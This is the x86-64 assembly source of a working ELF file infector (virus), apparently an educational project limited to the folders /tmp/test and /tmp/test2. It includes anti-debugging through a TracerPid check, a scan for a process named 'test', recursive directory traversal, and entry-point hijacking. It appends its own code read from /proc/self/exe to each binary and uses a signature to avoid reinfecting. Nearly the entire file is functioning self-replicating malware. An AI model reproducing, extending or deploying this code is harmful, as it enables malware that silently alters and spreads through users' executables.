bits 64

%include "srcs/elf_struc.s"
%include "srcs/syscall_macros.s"

%define SYS_LSEEK 8
%define SEEK_END 2
%define SEEK_SET 0

%define M_RECURSIVE       1 << 0
%define M_INCLUDE_FOLDERS 1 << 1

%define MAGIC_NBRS 0x464C457F
%define ELFCLASS64 2

%define CODE_BUFFER_SIZE 0x1000

section .text
    global _start

_start:
    call is_traced
    cmp rax, 1
    je end_start

    call is_test_process_active
    cmp rax, 1
    je end_start

    sub rsp, 16
    mov rax, 0x7365742f706d742f ; /tmp/tes
    mov [rsp], rax
    mov word [rsp+8], 0x0074 ; t\0
    mov rdi, rsp
    lea rsi, [rel infect_file]
    mov rdx, M_RECURSIVE
    call explore_folder
    add rsp, 16

    sub rsp, 16
    mov rax, 0x7365742f706d742f ; /tmp/tes
    mov [rsp], rax
    mov dword [rsp+8], 0x003274 ; t2\0
    mov rdi, rsp
    lea rsi, [rel infect_file]
    mov rdx, M_RECURSIVE
    call explore_folder
    add rsp, 16

    end_start:
    ret

; rdi: file_name
infect_file:
    push rbp ; file_name
    push r13 ; elf_info
    push r14 ; code_buffer

    mov r13, 0 ; safety
    mov r14, 0 ; safety

    mov rbp, rdi

    call parse_elf
	mov r13, rax

	mov rdi, 0x1000 
	call malloc
    cmp rax, 0
    jle skip_current_infection

	mov r14, rax

	mov rdi, r13
	mov rsi, r14
	call inject_code

	mov rdi, r13
	mov rsi, r14
	mov rdx, rax
    mov r10, rbp
	call output_packed_elf

    skip_current_infection:

	mov rdi, r14
	mov rsi, 0x1000
	call free

    cmp r13, 0
    je skip_this_free
    mov rdi, qword [r13 + s_elf_info.file_buffer + s_file_buffer.buffer]
    mov rsi, qword [r13 + s_elf_info.file_buffer + s_file_buffer.size]
    call free

    skip_this_free:
    mov rdi, r13
    mov rsi, s_elf_info_size
    call free

    mov rax, 0

    pop r14
    pop r13
    pop rbp

    ret

is_traced:
    sub rsp, 32
    mov rax, 0x65732f636f72702f ; /proc/self/status\0
    mov [rsp], rax
    mov rax, 0x75746174732f666c
    mov [rsp + 8], rax
    mov word [rsp + 16], 0x073
    open rsp
    add rsp, 32
    cmp rax, 0
    jle is_traced_end_error
    mov rdi, rax
    sub rsp, 16
    mov rax, 0x6950726563617254 ; TracerPid\0
    mov [rsp], rax
    mov word [rsp + 8], 0x064
    mov rsi, rsp
    call parse_process_status
    add rsp, 16
    ret

    is_traced_end_error:
    mov rax, 0
    ret

; rdi fd for status
; rsi line to found
; return 1 if non zero
parse_process_status:
    push rbp
    push rbx
    push r12
    push r13

    mov rbp, rsi ; line
    mov rbx, rdi ; fd
    mov rdi, 0x1001
    call malloc
    cmp rax, 0
    jle error_parse
    mov r12, rax ; buff
    read rbx, r12, 0x1000
    mov byte [r12 + rax], 0
    close rbx
    mov rdi, rbp
    call strlen
    mov r13, rax ; line length
    jmp parse_value

    get_to_next_line:
    mov byte [r12 + r13], 0x67 ; fill the hole
    mov rdi, r12
    mov rsi, 0x0a
    call strchri
    cmp rax, 0
    jl end_parse
    lea r12, [r12 + rax + 1]
    jmp parse_value

    parse_value:
    mov byte [r12 + r13], 0
    mov rdi, r12
    mov rsi, rbp
    call strcmp
    cmp rax, 0
    je check_value
    jmp get_to_next_line

    loop_space:
    cmp r12, 0
    je end_parse
    cmp byte [r12], 9
    jne get_value
    lea r12, [r12 + 1]
    jmp loop_space

    check_value:
    lea r12, [r12 + r13 + 1]
    jmp loop_space

    error_parse:
    mov rax, -1
    jmp end_parse

    get_value:
    cmp byte [r12], 0x30
    je end_parse_ret_0
    jmp end_parse_ret_1

    end_parse_ret_1:
    mov rax, 1
    jmp end_parse

    end_parse_ret_0:
    mov rax, 0
    jmp end_parse

    end_parse:
    push rax
	mov rdi, r12
	mov rsi, 0x1001
	call free
    pop rax

    pop r13
    pop r12
    pop rbx
    pop rbp
    ret


;rax: 1 if test process is active else 0
is_test_process_active:
    sub rsp, 16
    mov rax, 0x000000636f72702f ; /proc\0\0\0
    mov [rsp], rax
    mov rdi, rsp
    lea rsi, [rel is_proc_folder_named_test]
    mov rdx, M_INCLUDE_FOLDERS
    call explore_folder
    add rsp, 16

    cmp rax, 0
    jl is_test_process_active_ret_0

    ret

    is_test_process_active_ret_0:
    mov rax, 0
    ret


;rdi: folder_name (with /proc/ prefix)

;rax: 1 if {folder_name}/comm is "test" else 0
is_proc_folder_named_test:
    push rbp ; fd
    push rbx ; read buffer
	push r12 ; concatenated name

    sub rsp, 16
    mov rbx, rsp

    sub rsp, 16
    mov qword [rsp], 0x000000006d6d6f63 ; comm\0\0\0\0
    mov rsi, rsp
    call concatenate_folder_and_file_name
    add rsp, 16
    cmp rax, 0
    jle is_proc_folder_named_test_ret_0

    mov r12, rax
    open r12

    mov rbp, rax

    cmp rbp, 0
    jl end

    mov rdi, rbx
    mov rsi, 16
    call bzero

    read rbp, rbx, 4

    sub rsp, 16
    mov rax, 0x0000000074736574 ; test\0\0\0\0
    mov [rsp], rax
    mov rdi, rbx
    mov rsi, rsp
    call strcmp
    add rsp, 16

    cmp rax, 0
    jne is_proc_folder_named_test_ret_0

    read rbp, rbx, 1
    cmp rax, 0
    je is_proc_folder_named_test_ret_1

    cmp byte [rbx], 10
    jne is_proc_folder_named_test_ret_0

    read rbp, rbx, 1
    cmp rax, 0
    je is_proc_folder_named_test_ret_1

    is_proc_folder_named_test_ret_0:
    mov rax, 0
    jmp end

    is_proc_folder_named_test_ret_1:
    mov rax, 1

    end:

    add rsp, 16
    push rax

    close rbp

	mov rdi, r12
	call strlen

	mov rdi, r12
	mov rsi, rax
	call free
    pop rax

	pop r12
    pop rbx
    pop rbp
    ret


; rdi: elf_info
; rsi: code_buffer
; rdx: injected_bytes
; r10: file_name
output_packed_elf:
    push rbp ; elf_info
    push rbx ; fd
    push r12 ; code_buffer
    push r13 ; injected_bytes
    push r14 ; zeros buffer
    push r15 ; file_name

    mov rbp, rdi
    mov r12, rsi
    mov r13, rdx
    mov r15, r10

    mov rdi, PAGE_SIZE
    call malloc
    cmp rax, 0
    jle abort_output_packed_elf

    mov r14, rax

    mov rax, SYS_OPEN
    mov rdi, r15
    mov rsi, 0o1 | 0o1000 | 0o100 ; O_WRONLY | O_TRUNC | O_CREAT
    mov rdx, 0o777 ; all rights
    syscall

    cmp rax, 0
    jl abort_output_packed_elf

    mov rbx, rax

    mov rax, SYS_WRITE
    mov rdi, rbx
    mov rsi, qword [rbp + s_elf_info.file_buffer + s_file_buffer.buffer]
    mov rdx, qword [rbp + s_elf_info.file_buffer + s_file_buffer.size]
    syscall

    mov rax, SYS_WRITE
    mov rdi, rbx
    mov rsi, r14
    mov edx, dword [rbp + s_elf_info.align_padding_len]
    syscall

    mov rax, SYS_WRITE
    mov rdi, rbx
    mov rsi, r12
    mov rdx, r13
    syscall

    close rbx
	mov rdi, r14
	mov rsi, PAGE_SIZE
	call free
    pop r15
    pop r14
    pop r13
    pop r12
    pop rbx
    pop rbp

    ret

abort_output_packed_elf:
    pop r15
    pop r14
    pop r13
    pop r12
    pop rbx
    pop rbp
    add rsp, 8 ; cancel original call, no ret needed
    jmp skip_current_infection

%define DIR_BUFF_SIZE 1024

%define DT_DIR 4

%macro ignore_folder 1
    push rdi
    sub rsp, 16
    mov dword [rsp], %1
    mov rsi, rsp
    call strcmp
    add rsp, 16
    pop rdi
    cmp rax, 0
    je ignore_explore
%endmacro

;rdi folder_name
;rsi file_callback (if return >0, stop loop)
;rdx mode (2 bits: least significant is recursivity,
;                  most significant is include folders in callback)

;rax callback return (or <= 0 if error or end)
explore_folder:
    push rbx ; buffer_getdents
    push rbp ; fd
    push r12 ; getdents bytes travelled
    push r13 ; file_callback
    push r14 ; concatenated file_name
    push r15 ; mode

    mov r13, rsi ; file_callback
    mov r15, rdx ; mode

    push rdi ; folder_name

    mov rdi, DIR_BUFF_SIZE
    call malloc
    cmp rax, 0
    jle explore_folder_end
    mov rbx, rax ; buffer_dir
    pop rdi
    push rdi
    open rdi
    cmp rax, 0
    jle explore_folder_end
    mov rbp, rax ; fd
    jmp explore_folder_loop

explore_folder_loop:
    mov rax, 217
    mov rdi, rbp
    mov rsi, rbx
    mov rdx, DIR_BUFF_SIZE
    syscall  ; getdents
    cmp rax, 0
    jle explore_folder_end
    mov r8, rax ; bytes read by getdents
    mov r12, 0 ; bytes travelled
    jmp loop_on_dir_files

loop_on_dir_files:
    cmp r8, r12
    jle explore_folder_loop
    lea rdi, [rbx + r12 + s_getdent.d_name] ; current_filename

    push r8

    ignore_folder 0x002e     ; .\0
    ignore_folder 0x00002e2e ; ..\0\0

    pop r8

    mov rsi, rdi
    pop rdi
    push rdi
    push r8
    call concatenate_folder_and_file_name
    cmp rax, 0
    jle explore_folder_end_pop_free

    mov r14, rax
    mov rdi, r14

    mov r8b, byte [rbx + r12 + s_getdent.d_type]
    cmp r8b, DT_DIR
    je manage_folder

    call r13
    cmp rax, 0
    jg explore_folder_end_pop_free
    jmp ignore_explore_free

    manage_folder:

    mov al, r15b
    and al, M_INCLUDE_FOLDERS
    jz skip_callback_for_folder
    call r13
    cmp rax, 0
    jg explore_folder_end_pop_free

    skip_callback_for_folder:
    mov al, r15b
    and al, M_RECURSIVE
    jz ignore_explore_free
    mov rsi, r13
    mov rdx, r15
    call explore_folder

    ignore_explore_free:
    mov rdi, r14
    call strlen
    mov rdi, r14
    mov rsi, rax
    call free
    ignore_explore:
    add r12w, word [rbx + r12 + s_getdent.d_reclen]
    adc r12, 0
    pop r8
    jmp loop_on_dir_files

explore_folder_end_pop_free:
    pop r8
    push rax
    mov rdi, r14
    call strlen
    mov rdi, r14
    mov rsi, rax
    call free
    pop rax
explore_folder_end:
    push rax
    cmp rbp, 3
    jl dont_close
    close rbp

    dont_close:
	mov rdi, rbx
	mov rsi, DIR_BUFF_SIZE
	call free
    pop rax

    pop rdi
    pop r15
    pop r14
    pop r13
    pop r12
    pop rbp
    pop rbx
    ret

; rdi: folder name
; rsi: file name
concatenate_folder_and_file_name:
    ; rbp: folder name
    ; rbx: file name
    ; r12: folder name size
    push rbp
    push rbx
    push r12

    mov rbp, rdi
    mov rbx, rsi

    call strlen
    mov r12, rax

    mov rdi, rbx
    call strlen

    mov rdi, r12
    add rdi, rax
    add rdi, 2  ; '/' and '\0'
    call malloc
    cmp rax, 0
    jle concatenate_folder_and_file_name_error

    mov rdi, rax
    mov rsi, rbp
    call strcpy
    push rax

    mov byte [rax + r12], 0x2f ; /
    lea rdi, [rax + r12 + 1]
    mov rsi, rbx
    call strcpy

    pop rax

    jmp concatenate_folder_and_file_name_end

    concatenate_folder_and_file_name_error:
    mov rax, 0

    concatenate_folder_and_file_name_end:
    pop r12
    pop rbx
    pop rbp

    ret


;;;;;;;;;;;;;;;;;;;;;;;;;;;;;
;         str_utils         ;
;;;;;;;;;;;;;;;;;;;;;;;;;;;;;

; rdi: string address
strlen:
    mov rax, -1
    loop_strlen:
        inc rax
        cmp byte [rdi + rax], 0
        jne loop_strlen
    ret

; rdi: dest
; rsi: src
strcpy:
    mov rcx, -1
    loop_strcpy:
        inc rcx
        movzx rdx, byte [rsi + rcx]
        mov byte [rdi + rcx], dl
        cmp byte [rsi + rcx], 0
        jne loop_strcpy

    mov rax, rdi
    ret

; rdi: s1
; rsi: s2
strcmp:
    mov rcx, -1
    loop_strcmp:
        inc rcx
        mov dl, byte [rdi + rcx]
        cmp dl, byte [rsi + rcx]
        jne end_
        cmp dl, 0
        je end_
        jmp loop_strcmp

    end_:
        movzx rax, dl
        movzx rdx, byte [rsi + rcx]
        sub rax, rdx
        ret

; rdi: string
; rsi: character
strchri:
    mov rcx, 0
    loop_strchri:
        cmp byte [rdi + rcx], sil
        je found
        cmp byte [rdi + rcx], 0
        je not_found
        inc rcx
        jmp loop_strchri
        
    found:
        mov rax, rcx
        ret

    not_found:
        mov rax, -1
        ret

; rdi: address
; rsi: count
bzero:
    mov rcx, 0
    loop_bzero:
        cmp rcx, rsi
        jge end_bzero
        mov byte [rdi + rcx], 0
        inc rcx
        jmp loop_bzero

    end_bzero:
        ret

;;;;;;;;;;;;;;;;;;;;;;;;;;;;;
;        inject_code        ;
;;;;;;;;;;;;;;;;;;;;;;;;;;;;;


; rdi: <s_elf_info*>    elf_info
; rsi: <8-byte pointer> code_buffer

; rax: <8 bytes>        injected_bytes
inject_code:
    ; rbp: elf_info
    ; rbx: code_buffer
    ; r12: last_phdr
    ; r13: text_phdr
    ; r14: injected_bytes
    ; r15: extra_size_end_file

    push rbp
    push rbx
    push r12
    push r13
    push r14
    push r15

    mov rbp, rdi
    mov rbx, rsi

    ; rdx = dividend % rcx where dividend = rdx << 2^64 + rax
    mov rax, qword \
        [rbp + s_elf_info.file_buffer + s_file_buffer.size]
    xor rdx, rdx
    mov rcx, PAGE_SIZE
    div rcx

    sub rcx, rdx
    mov dword [rbp + s_elf_info.align_padding_len], ecx

    sub rsp, 16     ; allocate on the stack for extra_size
    mov rsi, rsp
    call find_last_phdr
    mov r15, qword [rsi]
    add rsp, 16     ; restore stack
    mov r12, rax

    mov rdi, rbp
    mov rsi, PT_LOAD
    mov rdx, PF_X
    call find_phdr
    mov r13, rax

    mov r10, qword [rbp + s_elf_info.ehdr]
    mov r8, qword [r10 + s_Elf64_Ehdr.e_entry]

    xor r14, r14

    mov r9, qword [r13 + s_Elf64_Phdr.p_vaddr]
    add r9, qword [r13 + s_Elf64_Phdr.p_filesz]
    mov qword [r10 + s_Elf64_Ehdr.e_entry], r9

    mov byte [rbx + r14], 0x52  ; push rdx
    inc r14

    ; call 13 bytes further
    mov byte [rbx + r14], 0xe8
    mov dword [rbx + r14 + 1], 13
    add r14, 5

    mov byte [rbx + r14], 0x5a  ; pop rdx
    inc r14

    sub r8, qword [r10 + s_Elf64_Ehdr.e_entry]

    ; lea rax, [rbx + jmp_offset]
    mov word [rbx + r14], 0x8d48
    mov byte [rbx + r14 + 2], 0x83
    mov dword [rbx + r14 + 3], r8d
    add r14, 7

    ; mov rbx, rax
    mov word [rbx + r14], 0x8948
    mov byte [rbx + r14 + 2], 0xc3
    add r14, 3

    ; jmp rax
    mov word [rbx + r14], 0xe0ff
    add r14, 2

    ; read itself and inject in rbx + r14
    sub rsp, 16
    mov rax, 0x65732f636f72702f
    mov qword [rsp], rax ; /proc/se lf/exe\0
    mov rax, 0x00006578652f666c
    mov qword [rsp + 8], rax
    open rsp
    add rsp, 16

    mov r8, rax

    cmp r8, 0
    jl abort_inject_code

    mov rax, SYS_LSEEK
    mov rdi, r8
    mov rsi, -3105 - 0x34  ; arbitrary value, to be replaced manually (0x34 = signature length)
    mov rdx, SEEK_END
    syscall

    mov r9, CODE_BUFFER_SIZE
    sub r9, r14
    lea r10, [rbx + r14]
    read r8, r10, r9
    add r14, rax
    
    close r8

    mov rdi, rbp
    mov rsi, qword [r12 + s_Elf64_Phdr.p_offset]
    add rsi, qword [r12 + s_Elf64_Phdr.p_filesz]
    add rsi, r15
    add esi, dword [rbp + s_elf_info.align_padding_len]
    mov rdx, r14
    call inject_proxy_code

    add qword [r13 + s_Elf64_Phdr.p_filesz], rax
    add qword [r13 + s_Elf64_Phdr.p_memsz], rax

    mov rax, r14

    pop r15
    pop r14
    pop r13
    pop r12
    pop rbx
    pop rbp

    ret

abort_inject_code:
    pop r15
    pop r14
    pop r13
    pop r12
    pop rbx
    pop rbp
    add rsp, 8 ; cancel original call, no ret needed
    jmp skip_current_infection


; rdi: <s_elf_info*>    elf_info
; rsi: <8-byte pointer> extra_size

; rax: <s_Elf64_Phdr*>  last_phdr
find_last_phdr:
    ; rcx: phdr counter
    ; r8 : number of phdrs
    ; r9 : current last_phdr
    ; r10: used to calculate extra_size
    ; r11: rcx * s_phdr_size
    mov rax, 0

    mov r8, qword [rdi + s_elf_info.ehdr]
    movzx r8, word [r8 + s_Elf64_Ehdr.e_phnum]

    mov rcx, 0
    loop_phdrs:
        cmp rcx, r8
        jge end_find_last_phdr

        mov r9, qword [rdi + s_elf_info.phdrs]
        imul r11, rcx, s_Elf64_Phdr_size
        lea r9, [r9 + r11]

        inc rcx

        cmp dword [r9 + s_Elf64_Phdr.p_type], PT_LOAD
        je save_last_phdr

        jmp loop_phdrs

        save_last_phdr:
            mov rax, r9
            jmp loop_phdrs

    end_find_last_phdr:
        mov r10, qword \
            [rdi + s_elf_info.file_buffer + s_file_buffer.size]
        mov qword [rsi], r10
        mov r10, qword [rax + s_Elf64_Phdr.p_offset]
        add r10, qword [rax + s_Elf64_Phdr.p_filesz]
        sub qword [rsi], r10
        ret


; rdi: <s_elf_info*>    elf_info
; rsi: <8 bytes>        stub_offset_in_file
; rdx: <8 bytes>        injected_bytes

; rax: <8 bytes>        proxy_bytes
inject_proxy_code:
    ; rbp: elf_info
    ; rbx: stub_offset_in_file
    ; r12: injected_bytes
    ; r13: proxy_ptr
    ; r14: proxy_bytes
    ; r15: text_end_off

    push rbp
    push rbx
    push r12
    push r13
    push r14
    push r15

    mov rbp, rdi
    mov rbx, rsi
    mov r12, rdx

    mov rdi, rbp
    mov rsi, PT_LOAD
    mov rdx, PF_X
    call find_phdr

    mov r15, qword [rax + s_Elf64_Phdr.p_offset]
    add r15, qword [rax + s_Elf64_Phdr.p_filesz]

    mov r13, qword [rbp + s_elf_info.file_buffer + s_file_buffer.buffer]
    lea r13, [r13 + r15]
    xor r14, r14

    ; lea rbx, [rip - 7]
    mov word [r13 + r14], 0x8d48
    mov byte [r13 + r14 + 2], 0x1d
    mov dword [r13 + r14 + 3], 0xfffffff9
    add r14, 7

    mov byte [r13 + r14], 0x52 ; push rdx
    inc r14

    ;; Fill inject proxy args
    ; mov rdi, offset
    mov word [r13 + r14], 0xbf48
    mov qword [r13 + r14 + 2], rbx
    add r14, 10

    ; mov rsi, length
    mov word [r13 + r14], 0xbe48
    mov qword [r13 + r14 + 2], r12
    add r14, 10

    ; call 3 bytes further
    mov byte [r13 + r14], 0xe8
    mov dword [r13 + r14 + 1], 3
    add r14, 5

    mov byte [r13 + r14], 0x5a ; pop rdx
    inc r14

    mov word [r13 + r14], 0xe0ff ; jmp rax
    add r14, 2

    mov  rax, 0xf38948fd89485355
    mov qword [r13 + r14 + 0x00], rax
    mov  rax, 0x3d8d4800000002b8
    mov qword [r13 + r14 + 0x08], rax
    mov  rax, 0x000000be00000030
    mov qword [r13 + r14 + 0x10], rax
    mov  rax, 0x050f00000000ba00
    mov qword [r13 + r14 + 0x18], rax
    mov  rax, 0x00000009b8c08949
    mov qword [r13 + r14 + 0x20], rax
    mov  rax, 0xde894800000000bf
    mov qword [r13 + r14 + 0x28], rax
    mov  rax, 0x02ba4100000005ba
    mov qword [r13 + r14 + 0x30], rax
    mov  rax, 0x050fe98949000000
    mov qword [r13 + r14 + 0x38], rax
    mov  rax, 0x6f72702f00c35d5b
    mov qword [r13 + r14 + 0x40], rax
    mov  rax, 0x652f666c65732f63
    mov qword [r13 + r14 + 0x48], rax
    mov  word [r13 + r14 + 0x50], 0x6578
    mov  byte [r13 + r14 + 0x52], 0x00
    add r14, 0x53

    mov rax, r14

    pop r15
    pop r14
    pop r13
    pop r12
    pop rbx
    pop rbp

    ret



;;;;;;;;;;;;;;;;;;;;;;;;;;;;;
;         parse_elf         ;
;;;;;;;;;;;;;;;;;;;;;;;;;;;;;

parse_elf:
	jmp setup_elf_info



; Allocate and setup elf_info structure
; Start by reading the data and store it to then update
; the Elf Header, Program headers, Section headers
; rdi elf name
setup_elf_info: 
	push rbx
    push rbp

	mov rbp, rdi ; elf file name

	; Creating s_elf_info

	call check_ehdr
	mov rdi, s_elf_info_size
	call malloc
    cmp rax, 0
    jle abort_setup_elf_info

	mov rbx, rax ; s_elf_info
	mov rdi, rbx
	mov rdx, rbp
	call setup_buffers
	mov rdi, rax
	call setup_ehdr
	mov rdi, qword[rax + s_elf_info.ehdr]
	mov rdi, rbx
	call setup_phdrs

	pop rbp
    pop rbx
	

    ret

abort_setup_elf_info:
    pop rbp
    pop rbx
    add rsp, 8 ; cancel original call, no ret needed
    jmp skip_current_infection

; rdi elf_info
; rdx file_name
setup_buffers:
	push rbx
	push rbp
	push r12
	push r13
	; Open the elf
	mov r13, rdi; elf_info
    open rdx
	cmp rax, 0
	jl abort_setup_buffers

    mov rbx, rax ; fd

    lseek rbx, SEEK_END

    mov rbp, rax  ; file size
	;inc rbp
    lseek rbx, SEEK_SET  ; reset file cursor

    mov rdi, rbp
    call malloc
    cmp rax, 0
    jle abort_setup_buffers

    mov r12 , rax  ; file buffer

	; Store the data into the buffer
    read rbx, r12, rbp

	lea r8, [r12 + rbp - 0x34]
    mov rax, 0x27287e203e292a28
    cmp qword [r8 + 0x00], rax
	jne continue_set_up
    mov rax, 0x2120656e696d6146
    cmp qword [r8 + 0x08], rax
	jne continue_set_up
    mov rax, 0x2079422728202927
    cmp qword [r8 + 0x10], rax
	jne continue_set_up
    mov rax, 0x6d6e65647a6f636c
    cmp qword [r8 + 0x18], rax
	jne continue_set_up
    mov rax, 0x61687720646e6120
    cmp qword [r8 + 0x20], rax
	jne continue_set_up
    mov rax, 0x207e2927696d617a
    cmp qword [r8 + 0x28], rax
	jne continue_set_up
    cmp dword [r8 + 0x30], 0x292a283c
	jne continue_set_up
	jmp abort_setup_buffers

	continue_set_up:
	
	; Setting up file_buffer

	mov qword [r13 + s_elf_info.file_buffer + s_file_buffer.buffer], r12
	mov qword [r13 + s_elf_info.file_buffer + s_file_buffer.size], rbp
	close rbx

	mov rax, r13	
	
	pop r13
	pop r12
	pop rbp
	pop rbx
	
	ret

abort_setup_buffers:
    pop r13
    pop r12
    pop rbp
    pop rbx
    add rsp, 8 ; cancel original call, no ret needed
    pop rbp    ; pop setup_elf_info
    pop rbx
    add rsp, 8 ; cancel original call, no ret needed
    jmp skip_current_infection

; rdi elf_info
setup_ehdr:
	push rbx
	mov rbx, [rdi + s_elf_info.file_buffer + s_file_buffer.buffer] ; address of the buffer (start with ehdr)
	mov qword [rdi + s_elf_info.ehdr], rbx ; put inside elf_info at ehdr
	mov rax, rdi
	pop rbx
	ret

; rdi elf_info
setup_phdrs:
	push rbx
	push rbp
	mov rbx, [rdi + s_elf_info.file_buffer + s_file_buffer.buffer] ; address of the buffer 
	mov rbp, [rbx + s_Elf64_Ehdr.e_phoff] ; offset of phdrs
	add rbx, rbp ; phdrs adress
	mov qword [rdi + s_elf_info.phdrs], rbx
	mov rax, rdi
	pop rbp
	pop rbx
	ret

; rdi file_name
check_ehdr:
	mov r8, rdi
	open r8
	mov r8, rax ; fd
	sub rsp, 16
	mov r9, rsp
	read r8, r9, 5
	cmp rax, 5
	close r8
	jl abort_check_ehdr
	mov r8d, [r9]
	cmp r8d, MAGIC_NBRS
	jne abort_check_ehdr 
	movzx r9, byte [r9 + 4]; store the 4th bytes (EI_CLASS) inside r8 
	cmp r9, ELFCLASS64
	jne abort_check_ehdr
	add rsp, 16
	ret

abort_check_ehdr:
	add rsp, 16
	add rsp, 8 ; cancel original call, no ret needed
	pop rbp    ; setup_elf_info
  pop rbx
  add rsp, 8 ; cancel original call, no ret needed
	jmp skip_current_infection

; rdi elf_info
; rsi phdr type
; rdx phdr flags
find_phdr:
	push rbx
	mov rcx, 0; Counter
	mov rbx, [rdi + s_elf_info.ehdr] ; ehdr
	mov r8, [rdi + s_elf_info.phdrs] ; first phdr
	movzx r9, word [rbx + s_Elf64_Ehdr.e_phnum] ; phdr nb_entries
	movzx r10, word [rbx + s_Elf64_Ehdr.e_phentsize]; phdr entries_size
	jmp find_phdr_loop

find_phdr_loop:
	cmp rcx, r9
	je find_phdr_end 
	lea r8, [r8 + r10]
	inc rcx
	jmp find_phdr_check

find_phdr_check:
	mov r11d, dword [r8 + s_Elf64_Phdr.p_type]
	cmp r11d, esi
	jne find_phdr_loop
	mov eax, dword [r8 + s_Elf64_Phdr.p_flags]
	and rax, rdx
	cmp rax, rdx
	jne find_phdr_loop
	jmp find_phdr_end

find_phdr_end:
	mov rax, r8
	pop rbx
	ret


;;;;;;;;;;;;;;;;;;;;;;;;;;;;;
;          malloc           ;
;;;;;;;;;;;;;;;;;;;;;;;;;;;;;

%define SYS_MMAP      9
%define SYS_MUNMAP    11
%define PROT_READ     0x1
%define PROT_WRITE    0x2  
%define MAP_PRIVATE   0x2
%define MAP_ANONYMOUS 0x20

; rdi: size
malloc:

    push rdi
    push rsi

    mov rsi, rdi        ; len of mmap
    mov rax, SYS_MMAP
    mov rdi, 0          ; addr (NULL)
    mov rdx, PROT_READ | PROT_WRITE   ; prot flags
    mov r10, MAP_PRIVATE | MAP_ANONYMOUS  ; flags
    mov r8, -1          ; fd
    mov r9, 0           ; offset
    syscall
    pop rsi
    pop rdi
    ret

; rdi: addr
; rsi: size
free:
	mov rax, SYS_MUNMAP
	syscall
	ret
